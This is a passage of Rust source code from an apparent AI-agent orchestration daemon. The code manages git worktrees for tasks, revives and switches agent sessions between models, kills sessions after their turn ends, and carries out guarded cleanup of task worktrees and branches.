            let remote = repo.forge.as_ref().map_or("origin", |f| f.remote.as_str());
            self.git
                .restart_branch(repo_path, &task.branch, remote)
                .await?;
        }
        if !worktree.exists() {
            let goal = self.store.task_goal(task).await?;
            let base = self.store.task_base_branch(task).await?;
            // A subtask of a task from a goal lands on the named base of that
            // goal (goal-and-task-lifecycle, "Base in effect of a subtask").
            let named_base = match self.store.parent_of(task).await? {
                Some(parent) if parent.branch.is_empty() => parent.base_branch.is_some(),
                _ => goal.base_branch.is_some(),
            };
            let repo_path = Path::new(&repo.path);
            std::fs::create_dir_all(worktree.parent().unwrap())?;
            if self.uses_worker_base(task, &goal).await? {
                let remote = repo.forge.as_ref().map_or("origin", |f| f.remote.as_str());
                self.git
                    .add_linked_worktree(
                        repo_path,
                        &worktree,
                        &task.branch,
                        &base,
                        remote,
                        named_base,
                    )
                    .await?;
            } else {
                // A missing base would cut an orphan branch: right only on the
                // unborn base of the repository, never on a named base that is
                // gone (repositories-branches-and-worktrees, "Named base that is
                // gone at a start").
                if named_base
                    && !self
                        .git
                        .has_base(repo_path, &base, &repo.base_branch)
                        .await?
                {
                    return Err(MissingBase {
                        base,
                        repo_path: repo.path.clone(),
                    }
                    .into());
                }
                self.git
                    .add_worktree(repo_path, &worktree, &task.branch, &base)
                    .await?;
            }
        }
        if fresh {
            self.store.clear_fresh_branch(&task.id).await?;
        }
        self.store
            .set_task_worktree(&task.id, Some(&worktree.display().to_string()))
            .await?;
        // There is a tree to commit in now: follow what the branch does.
        self.branches.watch(task, Path::new(&repo.path));
        Ok(worktree)
    }

    /// The worktree that has the branch of `parent` checked out, which takes
    /// the squash of a far subtask (hosts). It is created where it is not on
    /// disk.
    pub(crate) async fn parent_worktree(
        &self,
        parent: &Task,
        repo: &Repository,
    ) -> Result<PathBuf> {
        let path = Path::new(&repo.path);
        if let Some(worktree) = self.git.worktree_on(path, &parent.branch).await? {
            return Ok(worktree);
        }
        let keep = parent.worktree_path.as_deref().map(PathBuf::from);
        let worktree = self.task_worktree(parent, repo, keep).await?;
        if self.git.worktree_on(path, &parent.branch).await?.is_none() {
            anyhow::bail!(
                "the worktree {} is not on the branch {}",
                worktree.display(),
                parent.branch
            );
        }
        Ok(worktree)
    }

    /// Merge each of `branches` into the task's branch, in order, in its
    /// worktree, which is created first where it is not on disk: the
    /// upstream branches a dependent starts on, and the base branch before
    /// its request opens (goal-and-task-lifecycle, "Start on the upstream
    /// branches"). Answers each branch that conflicts: it stays unmerged, for
    /// the agent of the column to merge, and the others are merged.
    pub async fn merge_into_task(
        &self,
        task: &Task,
        branches: &[String],
    ) -> Result<Vec<MergeConflict>> {
        let repo = self.store.get_repository(&task.repo_id).await?;
        let worktree = self
            .task_worktree(
                task,
                &repo,
                task.worktree_path.as_deref().map(PathBuf::from),
            )
            .await?;
        let mut conflicts = Vec::new();
        for branch in branches {
            conflicts.extend(self.git.merge_branch(&worktree, branch).await?);
        }
        Ok(conflicts)
    }

    /// What the agent of the task's column `step` reads about the merge
    /// conflicts that it has still to resolve: those recorded for the column
    /// whose commit is not on the task branch. `None` where there are none.
    pub(crate) async fn open_merge_conflicts(
        &self,
        task: &Task,
        step: &ariadne_store::GoalStep,
    ) -> Result<Option<String>> {
        let recorded = self.store.merge_conflicts(&task.id, &step.id).await?;
        if recorded.is_empty() {
            return Ok(None);
        }
        let repo = self.store.get_repository(&task.repo_id).await?;
        let branch = format!("refs/heads/{}", task.branch);
        let mut open = Vec::new();
        for conflict in recorded {
            if !self
                .git
                .is_ancestor(Path::new(&repo.path), &conflict.commit, &branch)
                .await?
            {
                open.push(conflict);
            }
        }
        Ok((!open.is_empty()).then(|| prompts::merge_conflicts(&open)))
    }

    /// Revive an ended session in a fresh agent process, continuing the same
    /// agent conversation via its stored internal id. The session itself is
    /// revived — same row, same id — so the caller gets back what it asked
    /// for. Used by `ariadne attach` when no agent is alive.
    /// `instruction: None` resumes into an idle agent so the user can type
    /// themselves.
    pub async fn revive_session(
        &self,
        session_id: &str,
        instruction: Option<&str>,
    ) -> Result<AgentSession> {
        let previous = self.store.get_session(session_id).await?;
        if self.session_process_alive(&previous).await {
            // Already alive — attaching needs nothing from us.
            return Ok(previous);
        }
        self.resume_in_place(previous, instruction).await
    }

    /// Relaunch a session's agent in place, alive or not: a fresh agent
    /// process on the same row and the same conversation, told
    /// `instruction` as its first turn. The process it replaces goes with
    /// the launch, and the session itself does not end — a relaunch is not
    /// an end (sessions-terminals-and-logs), so a console open over it stays
    /// open.
    pub async fn relaunch_session(
        &self,
        session_id: &str,
        instruction: &str,
    ) -> Result<AgentSession> {
        let previous = self.store.get_session(session_id).await?;
        self.resume_in_place(previous, Some(instruction)).await
    }

    /// The tail [`Self::revive_session`] and [`Self::relaunch_session`]
    /// share: the conversation to go back to, the directory to go back to it
    /// in, and the launch on the same row.
    async fn resume_in_place(
        &self,
        previous: AgentSession,
        instruction: Option<&str>,
    ) -> Result<AgentSession> {
        anyhow::ensure!(
            self.cfg.portable.allows_session(&previous),
            "worker maintenance blocks new work"
        );
        anyhow::ensure!(
            previous.seat() != Some(Seat::Explainer),
            "an explainer session runs once: start a new explanation"
        );
        let internal = previous
            .internal_session_id
            .as_deref()
            .context("session has no internal agent id to resume from")?;
        let goal = match previous.goal_id.as_deref() {
            Some(_) => Some(self.store.session_goal(&previous).await?),
            None => None,
        };
        if goal
            .as_ref()
            .is_some_and(|goal| goal.status() == ariadne_core::GoalStatus::Cancelled)
        {
            anyhow::bail!("cannot revive a session of a cancelled goal");
        }
        let task = match previous.task_id.as_deref() {
            Some(id) => Some(self.store.get_task(id).await?),
            None => None,
        };
        let cwd = match previous.worktree_path.as_deref().map(PathBuf::from) {
            Some(path) if path.is_dir() => path,
            _ => match &task {
                Some(task) => PathBuf::from(self.store.get_repository(&task.repo_id).await?.path),
                None if previous.pull_request_id.is_some() => {
                    let pull = self
                        .store
                        .get_pull_request(previous.pull_request_id.as_deref().unwrap_or_default())
                        .await?;
                    PathBuf::from(self.store.get_repository(&pull.repository_id).await?.path)
                }
                None => match &goal {
                    Some(goal) => {
                        PathBuf::from(self.store.get_repository(&goal.repository_id).await?.path)
                    }
                    None => anyhow::bail!("session has no goal, task or pull request"),
                },
            },
        };
        if !cwd.is_dir() {
            anyhow::bail!(
                "session working directory does not exist: {}",
                cwd.display()
            );
        }
        // A user can continue the conversation after its scheduled work ended.
        if goal
            .as_ref()
            .is_some_and(|goal| goal.status().is_terminal())
            || task
                .as_ref()
                .is_some_and(|task| task.status().is_terminal())
        {
            self.acp.preserve_user_resume(&previous.id);
        }
        let session = self.store.restart_session(&previous.id, None).await?;
        self.launch_resumed(&session, cwd, internal, instruction.unwrap_or(""))
            .await
    }

    /// Switch a session onto another pin. Keep its conversation when the
    /// registry agent stays the same and neither pin is on an AI gateway, and
    /// tell an idle agent there to go on.
    ///
    /// The old agent is cancelled, killed and reaped before anything new
    /// starts, so two agents never work on one seat. The old row is marked
    /// `exited` and keeps a `session.switched` event naming its successor
    /// and `reason`. The seat's pin moves with the switch, so a later spawn
    /// or resume of the seat runs on the new one.
    ///
    /// The new agent has no conversation to resume. It is briefed as a fresh
    /// spawn of its seat is, then handed the old session's history
    /// ([`handoff_text`]), then told what a resume would have told it.
    pub(crate) async fn switch_session(
        &self,
        session_id: &str,
        model: &str,
        effort: Option<&str>,
        reason: &str,
    ) -> Result<AgentSession> {
        let old = self.store.get_session(session_id).await?;
        // Held until the successor is up, so no scheduler pass finds the
        // seat empty in between and starts an agent of its own there.
        let _seats = self.acp.hold_seats(&old).await;
        anyhow::ensure!(
            self.cfg.portable.allows_session(&old),
            "worker maintenance blocks new work"
        );
        anyhow::ensure!(
            old.seat() != Some(Seat::Explainer),
            "an explainer session keeps its model: start a new explanation"
        );
        if old.goal_id.is_some()
            && self.store.session_goal(&old).await?.status() == GoalStatus::Cancelled
        {
            anyhow::bail!("cannot switch a session of a cancelled goal");
        }
        if old.is_step_agent()
            && let Some(task_id) = &old.task_id
        {
            anyhow::ensure!(
                !self.store.get_task(task_id).await?.waits_for_approval(),
                "the task waits for the approval of the user: switch its agent after the answer"
            );
        }
        // One successor per session: a switch repeated against the old id
        // would start a second agent on the seat. Two switches that race past
        // this check meet the unique index on `switched_from` instead.
        if let Some(successor) = self.store.switched_successor(&old.id).await? {
            anyhow::bail!(
                "session {} is already switched, to session {}",
                old.id,
                successor.id
            );
        }
        // An agent takes its AI gateway from its environment, so a switch to or
        // from one starts a new agent. A gateway that cannot serve the new
        // model refuses the switch while the old agent still runs.
        let on_gateway = self.registry.gateway_launch(model).await?.is_some()
            || self.registry.gateway_of(&old.model).await?.is_some()
            || self.acp.is_on_gateway(&old.id);
        if !on_gateway
            && ariadne_core::models::agent_of(&old.model) == ariadne_core::models::agent_of(model)
        {
            let pin = AgentPin {
                model: model.to_string(),
                effort: effort.map(str::to_string),
            };
            if self.acp.is_running(&old.id) {
                self.acp
                    .switch_pin(
                        &old.id,
                        model.split_once(':').map_or(model, |(_, value)| value),
                        effort,
                    )
                    .await?;
            }
            // Off the row before the pin moves: the switch is of the session
            // that leaves, so its `from_model` is the model left.
            crate::metrics::record_switch(&old, &pin.model, reason, reason == "exhausted", true);
            let session = self.store.set_session_pin(&old.id, &pin).await?;
            self.move_seat_pin(&old, &pin).await?;
            self.store
                .create_event(NewAgentEvent {
                    session_id: Some(old.id.clone()),
                    task_id: old.task_id.clone(),
                    kind: "session.switched".into(),
                    payload: serde_json::json!({
                        "session_id": old.id,
                        "to": old.id,
                        "model": pin.model,
                        "effort": pin.effort,
                        "reason": reason,
                    }),
                })
                .await?;
            // A turn that runs or is owed goes on by itself on the new pin.
            // An idle agent gets no other turn: tell it to go on.
            if self.acp.owes_turn(&old.id).await == Some(false)
                && let Some((text, kind)) = self.seat_resume(&old).await?
            {
                self.acp.send_prompt_of_kind(&old.id, text, kind)?;
            }
            return Ok(session);
        }
        self.acp.kill_and_wait(&old.id).await;
        // The old agent is gone, so a live agent on the seat now is another
        // session's: the seat is taken, and this switch starts nothing.
        if let Some(seat) = old.seat()
            && (old.goal_id.is_some() || old.task_id.is_some())
        {
            self.assert_no_live_session(
                old.goal_id.as_deref(),
                old.task_id.as_deref(),
                seat,
                old.task_agent_id.as_deref(),
            )
            .await?;
        }

        let plan = match old.seat() {
            None => anyhow::bail!("session has no seat"),
            Some(Seat::Orchestrator) if !old.orchestrates_task() => {
                self.orchestrator_switch(&old).await?
            }
            Some(_) if old.pull_request_id.is_some() => self.pull_request_switch(&old).await?,
            Some(Seat::Agent | Seat::Orchestrator) => self.agent_switch(&old).await?,
            Some(Seat::Reviewer | Seat::Keeper | Seat::Explainer) => {
                anyhow::bail!("a review or keeper session works for a request")
            }
        };
        let events = self.store.list_session_events(&old.id).await?;
        let handoff = handoff_text(&events, HANDOFF_BUDGET);
        let prompt = [plan.briefing, Some(handoff), plan.resume]
            .into_iter()
            .flatten()
            .collect::<Vec<_>>()
            .join("\n\n");

        let pin = AgentPin {
            model: model.to_string(),
            effort: effort.map(str::to_string),
        };
        let session = self
            .store
            .create_switched_session(
                NewSession {
                    goal_id: old.goal_id.clone(),
                    task_id: old.task_id.clone(),
                    seat: old.seat(),
                    task_agent_id: old.task_agent_id.clone(),
                    model: pin.model.clone(),
                    effort: pin.effort.clone(),
                    worktree_path: plan.worktree.clone(),
                    pull_request_id: old.pull_request_id.clone(),
                },
                &old.id,
            )
            .await?;
        self.store
            .create_event(NewAgentEvent {
                session_id: Some(old.id.clone()),
                task_id: old.task_id.clone(),
                kind: "session.switched".into(),
                payload: serde_json::json!({
                    "session_id": old.id,
                    "to": session.id,
                    "model": pin.model,
                    "effort": pin.effort,
                    "reason": reason,
                }),
            })
            .await?;
        crate::metrics::record_switch(&old, &pin.model, reason, reason == "exhausted", false);
        self.store
            .set_session_status(&old.id, SessionStatus::Exited)
            .await?;
        self.move_seat_pin(&old, &pin).await?;

        self.spawn(&session, plan.cwd, prompt).await?;
        self.store
            .get_session(&session.id)
            .await
            .map_err(Into::into)
    }

    /// Move the pin of the seat a switched session sits on, so a later spawn
    /// or resume of the seat runs on the new one: the goal's for an
    /// orchestrator, the staffed agent's for a column's agent.
    /// A review session has no seat pin to move.
    async fn move_seat_pin(&self, old: &AgentSession, pin: &AgentPin) -> Result<()> {
        match (old.seat(), &old.task_agent_id, &old.goal_id) {
            (Some(Seat::Orchestrator), _, Some(goal_id)) => {
                self.store.set_goal_pin(goal_id, pin).await?;
            }
            (Some(Seat::Agent | Seat::Orchestrator), Some(agent_id), _) => {
                self.store.set_agent_pin(agent_id, pin).await?;
            }
            _ => {}
        }
        Ok(())
    }

    /// The nudge that restarts the work of `session`'s seat, with its prompt
    /// kind: the orchestrator's resume, or the resume of its column. A
    /// request's session has none: the next news is what it works on.
    async fn seat_resume(&self, session: &AgentSession) -> Result<Option<(String, PromptKind)>> {
        if session.pull_request_id.is_some() {
            return Ok(None);
        }
        match session.seat() {
            Some(Seat::Orchestrator) if !session.orchestrates_task() => {
                let goal = self.store.session_goal(session).await?;
                let template = prompts::template_for(PromptKind::OrchestratorResume);
                Ok(Some((
                    prompts::orchestrator_resume_briefing(template, &goal),
                    PromptKind::OrchestratorResume,
                )))
            }
            Some(Seat::Agent | Seat::Orchestrator) => {
                let Some(task_id) = session.task_id.as_deref() else {
                    return Ok(None);
                };
                let task = self.store.get_task(task_id).await?;
                let steps = self.store.task_steps(&task).await?;
                let text = if steps.is_empty() {
                    prompts::task_resume(&task)
                } else {
                    let Some(agent_id) = session.task_agent_id.as_deref() else {
                        return Ok(None);
                    };
                    // The agent resumes on a column it works: its own, one
                    // that runs in its session, or its member of a parallel
                    // step while that one runs (workflows).
                    let current = self.store.current_agents(&task).await?;
                    let on = steps.iter().find(|s| Some(&s.id) == task.step.as_ref());
                    let work = current
                        .iter()
                        .find(|agent| agent.id == agent_id)
                        .zip(on)
                        .and_then(|(agent, step)| StepWork::of(&steps, step, &agent.step));
                    let Some(work) = work else {
                        return Ok(None);
                    };
                    let template = prompts::template_for(PromptKind::AgentResume);
                    prompts::agent_resume(template, &task, work.part)
                };
                Ok(Some((text, PromptKind::AgentResume)))
            }
            _ => Ok(None),
        }
    }

    /// The orchestrator's switch: the goal's repository and briefing,
    /// and the nudge a quiet orchestrator gets.
    async fn orchestrator_switch(&self, old: &AgentSession) -> Result<SwitchPlan> {
        let goal_id = old.goal_id.as_deref().context("session has no goal")?;
        let goal = self.store.get_goal(goal_id).await?;
        let repo = self.store.get_repository(&goal.repository_id).await?;
        let briefing = self.orchestrator_briefing(&goal, &repo).await?;
        let template = prompts::template_for(PromptKind::OrchestratorResume);
        let resume = prompts::orchestrator_resume_briefing(template, &goal);
        Ok(SwitchPlan {
            worktree: None,
            cwd: PathBuf::from(&repo.path),
            briefing: Some(briefing),
            resume: Some(resume),
        })
    }

    /// A column agent's switch: the task's one worktree, the briefing a fresh
    /// session reads on the column's last entry, the return report whole
    /// included, and the nudge a quiet agent gets. The old session read that
    /// entry already, so the scheduler sends it again to nobody.
    async fn agent_switch(&self, old: &AgentSession) -> Result<SwitchPlan> {
        let task = self
            .store
            .get_task(old.task_id.as_deref().context("agent has no task")?)
            .await?;
        let agent_id = old
            .task_agent_id
            .as_deref()
            .context("session has no staffed agent")?;
        let agent = self.store.get_task_agent(agent_id).await?;
        let steps = self.store.task_steps(&task).await?;
        // A switch while the task is in a column that runs in this agent's
        // session briefs on that column (workflows); else on the agent's own.
        let work_of = |step| StepWork::of(&steps, step, &agent.step);
        let work = steps
            .iter()
            .find(|step| Some(&step.id) == task.step.as_ref())
            .and_then(work_of)
            .or_else(|| {
                let own = |work: &StepWork<'_>| work.part.id == agent.step;
                steps.iter().filter_map(work_of).find(own)
            });
        if work.is_none() && !steps.is_empty() {
            anyhow::bail!("the agent's column is not one of the task's");
        }
        let (cwd, worktree) = self
            .agent_place(
                &task,
                task.worktree_path
                    .clone()
                    .or_else(|| old.worktree_path.clone())
                    .map(PathBuf::from),
            )
            .await?;
        let (briefing, resume) = match work {
            Some(work) => {
                let mut transitions = self.store.list_task_transitions(&task.id).await?;
                let entry = transitions.iter().rposition(|t| t.enters(&work.step.id));
                transitions.truncate(entry.map_or(0, |i| i + 1));
                let (mut briefing, _) = self
                    .column_entry_briefing(&task, &steps, work, &transitions, true)
                    .await?;
                if let Some(brief) = &agent.brief {
                    briefing.push_str("\n\n");
                    briefing.push_str(brief);
                }
                let template = prompts::template_for(PromptKind::AgentResume);
                (briefing, prompts::agent_resume(template, &task, work.part))
            }
            None => (
                self.task_first_briefing(&task).await?,
                prompts::task_resume(&task),
            ),
        };
        Ok(SwitchPlan {
            worktree,
            cwd,
            briefing: Some(briefing),
            resume: Some(resume),
        })
    }

    /// Kill a session's agent process — the daemon-owned child — and mark
    /// the session exited.
    ///
    /// The session's next launch waits for the reap, off the caller's path:
    /// the driver is still cancelling the turn, and a resume must not start
    /// beside it.
    pub async fn kill_session(&self, session_id: &str) -> Result<()> {
        kill_session(&self.store, &self.acp, session_id).await
    }

    /// Kill a session once its running turn stops, or once
    /// [`crate::timeouts::Timeouts::turn_end_grace`] runs out, whichever
    /// comes first. The call that ended the session's work is a tool call of
    /// that turn, and its result reaches the agent before the kill does. A
    /// session with no running turn is killed at once.
    ///
    /// The kill still waits when this returns. Once the agent process is
    /// reaped, the scheduler is woken for `task_id`, where there is one, so
    /// its cleanup can go on: a worktree removed while the agent still runs
    /// is one it may still write to.
    pub(crate) async fn kill_session_after_turn(&self, session_id: &str, task_id: Option<&str>) {
        if !self.acp.hold_kill(session_id) {
            return;
        }
        let turn_end = self.acp.turn_end(session_id).await;
        if turn_end.is_some() {
            tracing::info!(task = task_id, session = %session_id, "the agent's turn ends before its kill");
        }
        let (store, acp) = (self.store.clone(), self.acp.clone());
        let (session_id, task_id) = (session_id.to_string(), task_id.map(str::to_string));
        // A submission ends its explainer here, and its cut worktree goes
        // with the agent (explanations).
        let cut = self
            .store
            .get_session(&session_id)
            .await
            .ok()
            .and_then(|session| self.explanation_cut(&session));
        let git = self.git.clone();
        tokio::spawn(async move {
            if let Some(turn_end) = turn_end {
                turn_end.await;
            }
            match kill_gated_session(&store, &acp, &session_id).await {
                Ok(reaped) => {
                    reaped.await;
                    if let Some(cut) = cut {
                        remove_cut(&git, &cut).await;
                    }
                }
                Err(e) => {
                    tracing::warn!(session = %session_id, error = %e, "killing the agent session failed");
                }
            }
            acp.release_kill(&session_id);
            if let Some(task_id) = task_id {
                acp.wake_task(&task_id);
            }
        });
    }

    /// End each agent of a task that waits for the user, once its turn ends
    /// (scheduler-attention-and-watchdogs, "Quiet wait for an approval"). The
    /// next work starts it again on its own conversation. A session that the
    /// user resumed stays, and so does an explainer.
    pub(crate) async fn end_waiting_agents(&self, task_id: &str) -> Result<()> {
        let live = self
            .store
            .list_sessions(SessionFilter {
                task_id: Some(task_id.to_string()),
                live_only: true,
                ..Default::default()
            })
            .await?;
        for session in live {
            if !self.acp.is_user_resumed(&session.id) && session.seat() != Some(Seat::Explainer) {
                self.kill_session_after_turn(&session.id, Some(task_id))
                    .await;
            }
        }
        Ok(())
    }

    /// Follow the branch of every task that already has a worktree.
    ///
    /// What the daemon does once at startup: the watches live only as long as
    /// the process holding them, and the tasks in flight when the last one
    /// stopped are still being committed to. A task whose repository cannot be
    /// read is skipped rather than failing the sweep — the others are worth
    /// following either way.
    pub async fn watch_task_branches(&self) -> Result<()> {
        for task in self.store.list_tasks(TaskFilter::default()).await? {
            let repo = match self.store.get_repository(&task.repo_id).await {
                Ok(repo) => repo,
                Err(e) => {
                    tracing::warn!(task = %task.id, error = %e, "cannot follow the task branch");
                    continue;
                }
            };
            if worth_following(&task) {
                self.branches.watch(&task, Path::new(&repo.path));
            }
        }
        Ok(())
    }

    /// Cleanup after a finished/cancelled task: kill sessions, remove
    /// worktrees, optionally delete the branch. Idempotent: safe to call
    /// repeatedly on the same task.
    ///
    /// `remove_worktrees = false` keeps the worktree on disk (and therefore
    /// also the branch — the worktree has it checked out, which pins it) so
    /// finished or cancelled work can be inspected later.
    ///
    /// `let_turn_end` lets a session's running turn end before its kill
    /// ([`Self::kill_session_after_turn`]): for a task an agent's own step
    /// call ended. The worktree and the branch stay until every such
    /// session is gone; the kill wakes the scheduler, whose next pass here
    /// removes them.
    pub async fn cleanup_task(
        &self,
        task_id: &str,
        remove_worktrees: bool,
        delete_branch: bool,
        let_turn_end: bool,
    ) -> Result<()> {
        if self.store.source_task_reference(task_id).await?.is_some() {
            return Ok(());
        }
        let task = self.store.get_task(task_id).await?;
        let repo = self.store.get_repository(&task.repo_id).await?;
        let repo_path = PathBuf::from(&repo.path);
        // The task is over: whatever happens to its branch from here is not
        // something anybody is following it for.
        self.branches.unwatch(task_id);

        let mut kill_waits = false;
        for session in self
            .store
            .list_sessions(SessionFilter {
                task_id: Some(task.id.clone()),
                live_only: true,
                ..Default::default()
            })
            .await?
        {
            // An explainer reads the change of a task that is over as well
            // as of one under way: only its worktree going ends it
            // (explanations).
            if self.acp.is_user_resumed(&session.id) || session.seat() == Some(Seat::Explainer) {
                continue;
            }
            if let_turn_end {
                self.kill_session_after_turn(&session.id, Some(&task.id))
                    .await;
                kill_waits = true;
                continue;
            }
            if self.acp.is_running(&session.id) {
                tracing::info!(task = %task.id, session = %session.id, "cleanup: killing agent session");
            }
            self.kill_session(&session.id).await.ok();
        }

        if kill_waits {
            return Ok(());
        }
        if !remove_worktrees {
            self.store
                .record_task_cleanup(&task.id, TaskCleanup::default())
                .await?;
            return Ok(());
        }
        if self
            .store
            .list_sessions(SessionFilter {
                task_id: Some(task.id.clone()),
                ..Default::default()
            })
            .await?
            .iter()
            .any(|session| {
                // A held kill reads its session exited before the
                // agent process is reaped: the worktree waits on it.
                self.acp.is_user_resumed(&session.id) || self.acp.is_kill_held(&session.id)
            })
        {
            return Ok(());
        }

        // Tracked so the prune below runs only over a repository this call
        // actually changed: a settled task — its worktrees already gone —
        // is reconciled again every tick for as long as its goal stays
        // `cancelled` or `completed`, and a `git worktree prune` spawned on
        // every one of those ticks forever is a process the repository has
        // nothing new to tell it about.
        let mut removed_a_worktree = false;
        // Whether everything this call was asked to take down is gone: only
        // then is the cleanup recorded, and until then it stays owed.
        let mut complete = true;
        for session in self
            .store
            .list_sessions(SessionFilter {
                task_id: Some(task.id.clone()),
                ..Default::default()
            })
            .await?
        {
            // The worktree cut for an explanation goes with its
            // explanation, not with its task (explanations).
            if self.acp.is_user_resumed(&session.id) || self.explanation_cut(&session).is_some() {
                continue;
            }
            if let Some(wt) = &session.worktree_path {
                let wt = PathBuf::from(wt);
                if wt.exists() {
                    tracing::info!(task = %task.id, worktree = %wt.display(), "cleanup: removing worktree");
                    self.end_explainers_in(&wt).await?;
                    self.git.remove_worktree(&repo_path, &wt).await.ok();
                    removed_a_worktree = true;
                    complete &= !wt.exists();
                }
            }
        }
        if let Some(wt) = &task.worktree_path {
            let wt = PathBuf::from(wt);
            if wt.exists() {
                tracing::info!(task = %task.id, worktree = %wt.display(), "cleanup: removing worktree");
                self.end_explainers_in(&wt).await?;
                self.git.remove_worktree(&repo_path, &wt).await.ok();
                if wt.exists() {
                    tracing::warn!(task = %task.id, worktree = %wt.display(), "cleanup: worktree removal failed, will retry");
                } else {
                    removed_a_worktree = true;
                }
            }
            // Cleared only once the directory is actually gone: a goal
            // settled long ago is reconciled again every tick for as long
            // as this stays set, which is also what gets a failed removal
            // retried rather than forgotten.
            if !wt.exists() {
                self.store.set_task_worktree(&task.id, None).await?;
            } else {
                complete = false;
            }
        }
        if removed_a_worktree {
            self.git.prune_worktrees(&repo_path).await.ok();
        }
        // The base branch is never the task's own to delete, and neither is a
        // branch that unfinished work names as its base. A branch that a
        // recorded cleanup took down is not asked about again, and one whose
        // repository directory is gone went with it.
        if delete_branch
            && task.status() == TaskStatus::Finished
            && !task.branch.is_empty()
            && task.branch != repo.base_branch
            && repo_path.is_dir()
            && !self
                .store
                .task_cleanup(&task.id)
                .await?
                .is_some_and(|done| done.branch)
        {
            let deleted = match self.is_base_of_unfinished_work(&repo_path, &task).await {
                Ok(true) => Ok(()),
                Ok(false) => self.delete_task_branch(&repo_path, &task, complete).await,
                Err(e) => Err(e),
            };
            if let Err(e) = deleted {
                tracing::warn!(task = %task.id, branch = %task.branch, error = %format!("{e:#}"), "cleanup: branch removal failed, will retry");
                complete = false;
            }
        }
        if complete {
            let done = TaskCleanup {
                worktrees: true,
                branch: delete_branch,
            };
            self.store.record_task_cleanup(&task.id, done).await?;
        }
        Ok(())
    }

    /// Delete the branch of an ended task, unless a worktree that stays has it
    /// checked out. `worktrees_gone` tells if the worktrees of the task are
    /// down.
    async fn delete_task_branch(
        &self,
        repo_path: &Path,
        task: &Task,
        worktrees_gone: bool,
    ) -> Result<()> {
        match self.git.branch_exists(repo_path, &task.branch).await {
            // A worktree of the task that is still there has the branch
            // too, and its removal is what the next pass tries again.
            Ok(true) if !worktrees_gone => self.git.delete_branch(repo_path, &task.branch).await,
            Ok(true) => match self.release_branch(repo_path, task).await {
                Ok(held) if held.is_empty() => {
                    self.git.delete_branch(repo_path, &task.branch).await
                }
                // The branch is no longer the task's to delete: whoever
                // has it checked out keeps it, and the cleanup is
                // complete without it. So this is said once.
                Ok(held) => {
                    let held: Vec<String> =
                        held.iter().map(|wt| wt.display().to_string()).collect();
                    tracing::warn!(task = %task.id, branch = %task.branch, worktrees = %held.join(", "), "cleanup: the branch is checked out in a worktree that stays, keeping the branch");
                    Ok(())
                }
                Err(e) => Err(e),
            },
            Ok(false) => Ok(()),
            Err(e) => Err(e),
        }
    }

    /// Whether the branch of `task` is the named base of a goal or of a task
    /// that has not ended in the same checkout. One checkout can have two
    /// registrations, so the checkouts compare by their Git common directory.
    async fn is_base_of_unfinished_work(&self, repo_path: &Path, task: &Task) -> Result<bool> {
        let paths = self.store.checkouts_based_on(&task.branch).await?;
        if paths.is_empty() {
            return Ok(false);
        }
        let common = self.checkout_id(repo_path).await?;
        for path in paths {
            let path = Path::new(&path);
            if path.is_dir() && self.checkout_id(path).await? == common {
                return Ok(true);
            }
        }
        Ok(false)
    }

    async fn checkout_id(&self, repo_path: &Path) -> Result<PathBuf> {
        Ok(std::fs::canonicalize(
            self.git.common_dir(repo_path).await?,
        )?)
    }

    /// Take the branch of an ended task out of every worktree that still
    /// has it checked out, so the branch can be deleted, and answer with the
    /// worktrees that stay.
    ///
    /// The task's own worktrees are gone by now, so each one left is a
    /// worktree something else made on the branch, or the main checkout. The
    /// daemon removes one only under its own worktree root, only where no
    /// live session works in it, and only where Git finds nothing in it to
    /// lose. Any other stays as it is.
    async fn release_branch(&self, repo_path: &Path, task: &Task) -> Result<Vec<PathBuf>> {
        let holders = self
            .git
            .worktrees_on_branch(repo_path, &task.branch)
            .await?;
        if holders.is_empty() {
            return Ok(holders);
        }
        let root = std::fs::canonicalize(&self.cfg.worktree_root).ok();
        let in_use: Vec<PathBuf> = self
            .store
            .list_sessions(SessionFilter {
                live_only: true,
                ..Default::default()
            })
            .await?
            .into_iter()
            .filter_map(|session| session.worktree_path)
            .filter_map(|wt| std::fs::canonicalize(wt).ok())
            .collect();
        for holder in holders {
            let ours = std::fs::canonicalize(&holder).ok().is_some_and(|real| {
                root.as_deref().is_some_and(|root| real.starts_with(root))
                    && !in_use.contains(&real)
            });
            if ours {
                tracing::info!(task = %task.id, branch = %task.branch, worktree = %holder.display(), "cleanup: removing a clean worktree that has the branch checked out");
                self.end_explainers_in(&holder).await?;
                self.git
                    .remove_clean_worktree(repo_path, &holder)
                    .await
                    .ok();
            }
        }
        // Git says what still holds the branch, not the disk: a locked
        // worktree whose directory is gone survives the prune and holds it.
        self.git.prune_worktrees(repo_path).await?;
        self.git.worktrees_on_branch(repo_path, &task.branch).await
    }
}

/// Kill a session's agent process and mark the session exited
/// ([`Launcher::kill_session`]).
async fn kill_session(store: &Store, acp: &AcpRuntime, session_id: &str) -> Result<()> {
    tokio::spawn(kill_gated_session(store, acp, session_id).await?);
    Ok(())
}

/// [`kill_session`], answering with what resolves once the agent process is
/// reaped. The session's next launch waits until then.
async fn kill_gated_session(
    store: &Store,
    acp: &AcpRuntime,
    session_id: &str,
) -> Result<impl Future<Output = ()> + Send + use<>> {
    let session = store.get_session(session_id).await?;
    let (reaped, gate) = acp.kill_gated(&session.id);
    if session.status().is_live() {
        store
            .set_session_status(session_id, SessionStatus::Exited)
            .await?;
    }
    Ok(async move {
        reaped.await;
        drop(gate);
    })
}

/// A review session: its worktree detached at the request's head, its row,
/// and its agent (reviewing-a-request). The daemon staffs it on the pin asked
/// directly on the row; no goal, task or orchestrator is behind it. A request
/// of the user's own has none: its task's landing step keeps it (workflows),
/// unless the user asked Ariadne to keep it by hand instead, on a keeper
/// session of its own (babysitting-a-request-by-hand).
impl Launcher {
    /// Where a request's worktree is cut: one per request, named by its id.
    fn pull_request_worktree_path(&self, pull_request_id: &str) -> PathBuf {
        self.cfg.worktree_root.join(format!("pr-{pull_request_id}"))
    }

    /// A request's worktree, where it is still on disk.
    pub(crate) fn pull_request_worktree(&self, pull_request_id: &str) -> Option<PathBuf> {
        Some(self.pull_request_worktree_path(pull_request_id)).filter(|path| path.is_dir())
    }

    /// Whether a request's worktree is still on disk.
    pub(crate) fn pull_request_worktree_exists(&self, pull_request_id: &str) -> bool {
        self.pull_request_worktree_path(pull_request_id).exists()
    }

    /// Where a request's keeper worktree is cut
    /// (babysitting-a-request-by-hand): one per request, distinct from the
    /// reviewer's, since the two may run beside each other on the same request.
    fn keeper_worktree_path(&self, pull_request_id: &str) -> PathBuf {
        self.cfg
            .worktree_root
            .join(format!("pr-{pull_request_id}-keep"))
    }

    /// Whether a request's keeper worktree is still on disk.
